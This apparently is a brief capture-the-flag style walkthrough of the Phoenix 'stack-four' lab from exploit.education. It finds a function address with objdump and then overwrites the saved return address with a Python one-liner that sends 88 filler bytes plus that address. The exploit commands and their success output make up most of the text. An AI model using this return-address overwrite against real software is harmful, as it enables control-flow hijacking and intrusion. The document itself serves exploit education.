# stack-four

we understand that we have a buffer of 64 bytes and a print of the value stored in the return-address slot. we can exploit the fact that the address of the return address is printed: overflow the buffer and increment the bytes until we hit the address and it's changing.

first we get the address of the complete_level function:
```bash
user@phoenix-amd64:/opt/phoenix/amd64$ objdump -d stack-four | grep complete_level  
000000000040061d <complete_level>:
```

then we hit the address:
```bash
user@phoenix-amd64:/opt/phoenix/amd64$ python3 -c 'import sys; sys.stdout.buffer.write(b"1"*88 + b"\x1d\x06\x40")' | ./stack-four
Welcome to phoenix/stack-four, brought to you by https://exploit.education
and will be returning to 0x40061d
Congratulations, you've finished phoenix/stack-four :-) Well done!
```
